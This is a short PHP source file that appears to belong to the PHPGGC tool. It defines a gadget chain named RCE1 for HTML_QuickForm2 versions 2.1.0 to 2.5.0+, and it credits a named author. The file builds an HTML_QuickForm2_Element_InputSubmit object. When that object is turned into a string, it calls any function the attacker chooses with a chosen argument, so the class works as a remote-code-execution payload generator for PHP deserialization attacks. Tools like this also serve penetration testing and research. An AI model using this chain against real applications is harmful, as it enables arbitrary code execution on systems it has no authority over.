<?php

namespace GadgetChain\HTMLQuickForm2;

class RCE1 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '2.1.0 <= 2.5.0+';
    public static $vector = '__toString';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The function is called once, with the parameter as its only argument, when the object is converted to a string. Its return value is part of the returned string.';

    public function generate(array $parameters)
    {
        return new \HTML_QuickForm2_Element_InputSubmit(
            $parameters['function'],
            $parameters['parameter']
        );
    }
}
